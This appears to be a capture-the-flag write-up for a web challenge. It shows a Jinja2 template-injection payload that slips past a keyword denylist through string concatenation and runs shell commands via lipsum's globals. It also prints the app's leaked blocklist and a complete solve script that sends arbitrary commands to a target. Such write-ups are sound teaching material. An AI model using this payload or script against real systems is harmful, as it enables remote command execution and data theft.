# Greeting Card

**Event:** L3m0n CTF 2026
**Category:** web
**Flag:** `L3m0n{d24af30c605457aeb1535d240ba5b191}`

---

A live instance with one form field. The blurb: the marketing intern
"heard about SSTI once and added a filter, so they're sure it's fine."
Famous last words.

::: spoiler Hint
The filter only looks at the text you actually send. Jinja can assemble
forbidden words after the filter has already gone home for the day.
:::

## First look

`?name=Alice` comes back as `Hello, Alice! Welcome to L3mOn Corp.`, and
`?name={{7*7}}` comes back as `Hello, 49!`. Real Jinja, no sandbox around
it. Sending one banned word per request and watching the response splits
the vocabulary into two camps:

- **blocked:** `config`, `request`, `os`, `popen`, `system`, `import`,
  `eval`
- **still rendered:** `__`, `class`, `mro`, `subclasses`, `globals`,
  `attr`, `lipsum`, `self`, `cycler`

Blocked words return a normal 200 with a red `Blocked keyword detected!`.
Dunders pass on their own but the whole words don't, which says the check
is purely textual.

::: pitfall
My first working-looking chain, `{{ lipsum|attr('__globals__')|... }}`,
got blocked too - which means the *full dunder spelling* of each attribute
name is on the list, not just the bare word. The fix is the obvious one:
never let those characters sit adjacent in the request body.
:::

## Getting past it

Jinja's `~` concatenates strings at render time, so `('_'~'_')~'glob'~'als'~('_'~'_')`
evaluates to `__globals__` but never appears as a contiguous substring in
the request:

```jinja
{{ lipsum|attr(('_'~'_')~'glob'~'als'~('_'~'_'))|attr('get')('o'~'s')
   |attr('po'~'pen')('cat /tmp/flag.txt')|attr('read')() }}
```

::: insight
`lipsum` is `jinja2.utils.generate_lorem_ipsum`, and its module globals
already carry `os` - a free pass that skips the usual
`__subclasses__()` walk entirely.
:::

::: pitfall
You cannot chain `.read()` straight onto a filter call -
`|attr('popen')('id').read()` is a Jinja syntax error. The read has to go
through another filter, `|attr('read')()`. That cost me one request to
learn.
:::

## Reading the app back

With a shell I pulled the source. The denylist is literally commented:

```python
BLOCKLIST = [
    "config", "import", "os", "popen", "system", "subprocess",
    "__class__", "__mro__", "__globals__", "__subclasses__",
    "__builtins__", "request", "open(", "exec", "eval", "read(",
]
# Naive keyword blocklist - substring match on the raw, lowercased
# input. Meant to stop copy-pasted SSTI payloads, not a real sandbox.
```

::: note
`open(` and `read(` are on the list *with the trailing paren*, which is
exactly why `|attr('read')()` slips past while a literal `read(` in the
body does not. Small detail, whole bypass.
:::

The entrypoint explains where the flag lives:

```sh
: "${FLAG:?FLAG is required}"
printf '%s\n' "$FLAG" > /tmp/flag.txt
exec "$@"
```

The app runs out of `/tmp`, so the env var is also just sitting in a file
next to it. Both reads agree:

```session
$ python3 solve.py "cat /tmp/flag.txt"
L3m0n{d24af30c605457aeb1535d240ba5b191}

$ python3 solve.py "printenv FLAG"
L3m0n{d24af30c605457aeb1535d240ba5b191}
```

::: spoiler Show the full solve script
```python
#!/usr/bin/env python3
"""Greeting Card - Jinja2 SSTI past a substring denylist.

{{ customer name }} is rendered with render_template_string(). The denylist
is a lowercase substring check (config, os, popen, system, import, eval,
__class__/__mro__/__globals__/__subclasses__/__builtins__, request,
open(, exec, read(). Build every blocked token with `~` concatenation and
reach os through lipsum's module globals.

Usage: python3 solve.py "<shell command>" [base-url]
"""
import re, sys
import urllib.request, urllib.error

DEFAULT_URL = "https://<instance>.l3m0nctf.xyz/"


def fetch(url):
    r = urllib.request.Request(url)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            return resp.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.read().decode(errors="replace")


def payload(cmd):
    import urllib.parse
    tpl = ("{{ lipsum|attr(('_'~'_')~'glob'~'als'~('_'~'_'))"
           "|attr('get')('o'~'s')"
           "|attr('po'~'pen')(%r)|attr('read')() }}" % cmd)
    return urllib.parse.quote(tpl)


cmd = sys.argv[1] if len(sys.argv) > 1 else "cat /tmp/flag.txt"
base = sys.argv[2] if len(sys.argv) > 2 else DEFAULT_URL
out = fetch(base.rstrip("/") + "/?name=" + payload(cmd))
m = re.search(r"L3m0n\{[0-9a-f]{32}\}", out)
print(m.group(0) if m else out)
```
:::
